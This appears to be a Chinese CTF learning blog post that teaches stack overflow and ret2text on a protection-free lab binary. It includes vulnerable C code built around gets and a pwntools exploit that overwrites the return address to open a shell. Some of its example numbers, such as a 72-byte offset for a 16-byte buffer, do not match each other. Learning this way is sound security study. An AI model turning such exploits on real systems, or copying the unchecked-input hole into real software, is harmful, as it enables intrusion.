---
title: "PWN-1"
description: "二进制漏洞与利用——栈溢出与 ret2text"
date: 2026-12-10
categories:
  - PWN前置知识
  - CTFpwn
tags:
  - 栈溢出
  - ret2text
  - 学习笔记
image: "cover-pwn1.webp"
---

[TOC]

**前文：以下是我入门 PWN 的记录，欢迎各位前来观看，小弟领教！**

这是 PWN 系列的第一篇，我们从最经典的**栈溢出**（Stack Overflow）开始。

## 栈溢出是什么

先看一段"人畜无害"的代码：

```c
#include <stdio.h>

void vulnerable()
{
    char buf[16];
    gets(buf);          // 危险函数：不检查输入长度
    printf("hello, %s\n", buf);
}

int main()
{
    vulnerable();
    return 0;
}
```

所谓栈溢出，就是程序往栈上的缓冲区写入的数据超过了缓冲区本身的容量，多出来的部分会**覆盖栈上的其他数据**——比如函数的返回地址。

打个比方：栈就像一排连号的储物柜，`buf` 只租了 16 个柜子，但 `gets` 允许你一直往里塞东西，塞满 16 个之后就会强占后面别人的柜子。如果后面恰好放着"函数返回时该跳去哪里"的纸条（返回地址），那我们就能通过溢出让程序跳到任意地址。

> [!TIP]
> 本文实验环境：Ubuntu 22.04 x86-64，gcc 11.4，glibc 2.35，保护全关。

## 一个最小的例子

把上面的代码保存为 `vuln.c`，关闭所有保护编译：

```bash
gcc vuln.c -o vuln -fno-stack-protector -no-pie -z execstack
```

用 checksec 看一眼：

```text
[*] '/home/ctf/vuln'
    Arch:     amd64-64-little
    RELRO:    Partial RELRO
    Stack:    No canary found
    NX:       NX disabled
    PIE:      No PIE (0x400000)
```

## ret2text：返回到代码里的后门

ret2text 是最朴素的利用方式：程序里本来就有一段"后门"代码（比如直接调用 `system("/bin/sh")` 的函数），我们只需要把返回地址覆盖成它的地址。

假设程序里存在这样一个函数：

```c
void backdoor()
{
    system("/bin/sh");
}
```

它的地址可以通过 `objdump -d vuln | grep backdoor` 或 `readelf -s vuln | grep backdoor` 拿到，比如 `0x4011a9`。

### 确定偏移

在 pwndbg 里用 `cyclic` 生成一串有规律的字符，触发崩溃后看返回地址被哪 8 个字节覆盖：

```text
pwndbg> cyclic 100
aaaabaaacaaadaaaeaaafaaagaaahaaaiaaajaaakaaalaaamaaanaaaoaaapaaaqaaaraaasaaataaauaaavaaawaaaxaaayaaazaab
pwndbg> run
...
pwndbg> x/gx $rsp
0x7fffffffe2c8: 0x6161616c6161616b
pwndbg> cyclic -l 0x6161616c6161616b
72
```

得到偏移为 72 字节：前 72 字节填满缓冲区与栈帧，接下来的 8 字节就是返回地址。

### 编写 exp

```python
from pwn import *

backdoor_addr = 0x4011a9

io = process("./vuln")
payload = b"A" * 72 + p64(backdoor_addr)
io.sendline(payload)
io.interactive()
```

本地打通后换成 `remote("target", port)` 即可。

> [!WARNING]
> 远程环境的 libc 版本可能和本地不同。ret2text 不依赖 libc，所以可以直接打；但后续的 ret2libc 一定要先泄露 libc 基址再计算偏移。

## 小结

- 栈溢出的本质：写越界 → 覆盖返回地址
- ret2text 的前提：程序里存在现成的后门函数
- 固定三件套：**找偏移 → 找地址 → 构造 payload**

下一篇我们继续讲 ret2shellcode 和 NX 绕过。

<!-- PART3 -->